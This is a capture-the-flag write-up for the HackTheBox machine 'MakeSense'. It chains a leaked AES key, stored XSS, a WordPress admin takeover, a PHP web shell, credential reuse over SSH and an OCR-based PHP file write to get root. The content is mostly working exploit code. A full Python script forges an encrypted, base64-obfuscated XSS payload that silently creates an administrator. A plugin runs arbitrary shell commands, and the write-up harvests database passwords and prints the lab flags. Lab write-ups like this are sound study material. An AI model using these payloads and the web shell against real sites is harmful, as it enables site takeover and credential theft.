# HTB MakeSense — 10.129.189.231

The route was: forge a WordPress submission using an AES key exposed in the theme’s JavaScript, use the stored XSS it triggers to create a WordPress admin, upload a PHP command shell, pivot to SSH as walter, then abuse the root-owned OCR service on port 8001. I confirmed the flags directly on this instance. A public MakeSense walkthrough describes the same attack chain.HavocSec walkthrough (https://havocsec.dev/pentesting/hackthebox/htb-makesense-complete-writeup---client-side-crypto-stored-xss--root-php-dev-server)

## 1. Enumerate the host and site

A full TCP scan found SSH and HTTPS:

nmap -p- -T4 --min-rate 1200 --open 10.129.189.231
nmap -sC -sV -p 22,443 10.129.189.231

The TLS certificate named the site makesense.htb. I added it to /etc/hosts:

10.129.189.231 makesense.htb

The HTTPS site was WordPress with a custom webagency theme. The homepage exposed two useful JavaScript files:

curl -ks https://makesense.htb/ \
  | grep -Eo '/wp-content/themes/[^" ]+\.js[^" ]*' \
  | sort -u

I downloaded and inspected the theme scripts:

curl -ks https://makesense.htb/wp-content/themes/webagency/assets/js/main.js \
  -o main.js

curl -ks https://makesense.htb/wp-content/themes/webagency/assets/js/whisper/whisper-wrapper.js \
  -o whisper-wrapper.js

whisper-wrapper.js contained a hardcoded encryption key:

const ENCRYPTION_KEY = 'bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI';

The theme encrypted voice summaries in the browser, then sent them to WordPress. Since the key was public, I could create valid encrypted payloads containing arbitrary HTML. The contact form and save_voice_results AJAX action were available to anonymous users.

## 2. Forge a submission and create a WordPress admin

The following Python script fetches the homepage nonce, creates a contact submission, encrypts a stored-XSS payload, and attaches it as the summary. The XSS runs when the site’s admin reviews the submission. It fetches the WordPress user-creation nonce and creates an administrator account named svc_wp.

import base64
import hashlib
import json
import os
import re
import requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

BASE = "https://makesense.htb"
KEY = b"bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI"

s = requests.Session()
s.verify = False  # Lab certificate

home = s.get(BASE).text
nonce = re.search(r'"nonce":"([a-f0-9]+)"', home).group(1)

# This runs in the admin's browser session and creates an admin user.
js = r"""(async()=>{
  try {
    const page = await (await fetch('/wp-admin/user-new.php',
      {credentials:'include'})).text();
    const n = (page.match(/name=["']_wpnonce_create-user["']\s+value=["']([^"']+)/)||[])[1];
    if (!n) return;

    const f = new FormData();
    f.append('action', 'createuser');
    f.append('_wpnonce_create-user', n);
    f.append('_wp_http_referer', '/wp-admin/user-new.php');
    f.append('user_login', 'svc_wp');
    f.append('email', 'svc_wp@makesense.htb');
    f.append('pass1', 'S3rvice!2026');
    f.append('pass2', 'S3rvice!2026');
    f.append('pw_weak', 'on');
    f.append('send_user_notification', '');
    f.append('role', 'administrator');
    f.append('createuser', 'Add New User');

    await fetch('/wp-admin/user-new.php',
      {method:'POST', credentials:'include', body:f});
  } catch (e) {}
})();"""

xss = '<img src=x onerror="eval(atob(\'' + \
      base64.b64encode(js.encode()).decode() + '\'))">'

def encrypt(payload):
    key = hashlib.sha256(KEY).digest()
    iv = os.urandom(12)
    data = json.dumps(payload, separators=(",", ":")).encode()
    ciphertext = AESGCM(key).encrypt(iv, data, None)
    return base64.b64encode(iv + ciphertext).decode()

contact = s.post(BASE + "/wp-admin/admin-ajax.php", data={
    "action": "submit_contact_form",
    "nonce": nonce,
    "name": "Auditor",
    "email": "auditor@makesense.htb",
    "phone": "5551234567",
    "message": "Please review this urgent voice request in the dashboard.",
})
post_id = contact.json()["data"]["post_id"]

result = s.post(BASE + "/wp-admin/admin-ajax.php", data={
    "action": "save_voice_results",
    "nonce": nonce,
    "post_id": post_id,
    "encrypted_payload": encrypt({
        "transcription": "Hello, this is a normal transcript.",
        "summary": xss,
    }),
})
print(result.text)

The AJAX response confirmed the result was saved. After the admin reviewed it, I logged in with:

Username: svc_wp
Password: S3rvice!2026

## 3. Upload a WordPress plugin for command execution

As svc_wp, I created a small plugin whose PHP file executes the cmd request parameter:

<?php
/*
Plugin Name: MakeSense Ops
*/
if (isset($_REQUEST["cmd"])) {
    header("Content-Type: text/plain");
    system($_REQUEST["cmd"]);
    exit;
}

I packaged it as msops.zip, logged in to WordPress, fetched the upload page’s _wpnonce, and uploaded it through:

/wp-admin/update.php?action=upload-plugin

The file was then reachable at:

/wp-content/plugins/msops/msops.php

I verified execution with:

curl -ks 'https://makesense.htb/wp-content/plugins/msops/msops.php?cmd=id'

The response showed uid=33(www-data).

## 4. Pivot to SSH as walter

I read the database settings from wp-config.php through the plugin shell:

curl -ksG \
  --data-urlencode 'cmd=grep -E "DB_USER|DB_PASSWORD|DB_DIR|DB_FILE" /var/www/html/wp-config.php' \
  https://makesense.htb/wp-content/plugins/msops/msops.php

This revealed:

DB_USER: walter
DB_PASSWORD: JbhHDAEgXvri3!

Those credentials also worked for SSH:

ssh walter@makesense.htb

The user flag was in /home/walter/user.txt:

7ff3ce138f3dc4f690f98608943afa94

## 5. Tunnel to the local OCR service

Enumeration as walter showed a PHP development server running as root on localhost port 8001:

php -S 127.0.0.1:8001 -t /root/ocr4/

I forwarded the port over SSH:

ssh -L 8001:127.0.0.1:8001 walter@makesense.htb

The OCR service required HTTP Basic Auth, and the same walter password worked.

The app accepts a PNG as a base64 data URL, runs OCR on it, and lets the user save the recognized text under a chosen filename. Since the service serves files from its own root as PHP, I generated an image whose recognized text was:

<?php system("cat /root/root.txt");?>

I used ImageMagick to make the image:

convert -size 2400x260 xc:white \
  -font DejaVu-Sans-Mono -pointsize 84 -fill black \
  -gravity NorthWest -annotate +30+70 \
  '<?php system("cat /root/root.txt");?>' \
  /tmp/makesense_root.png

Then I submitted it, saved the OCR result as shell.php, and fetched the saved PHP file. This Python snippet keeps the same session cookie between OCR and save requests, as required by the app:

import base64
import re
import requests

s = requests.Session()
s.auth = ("walter", "JbhHDAEgXvri3!")

data_url = "data:image/png;base64," + base64.b64encode(
    open("/tmp/makesense_root.png", "rb").read()
).decode()

recognized = s.post("http://127.0.0.1:8001/", data={
    "canvas_image": data_url,
})
ocr_id = re.search(
    r'name="ocr_id" value="(ocr_[a-z0-9.]+)"',
    recognized.text
).group(1)

s.post("http://127.0.0.1:8001/", data={
    "ocr_id": ocr_id,
    "filename": "shell.php",
    "save_output": "1",
})

print(s.get("http://127.0.0.1:8001/saved/shell.php").text)

The root flag returned by the PHP service was:

e71eb48e2acefeb6a4ce99e981bc0900

The exploit-created svc_wp admin, msops plugin, and /root/ocr4/saved/shell.php remain on the target.
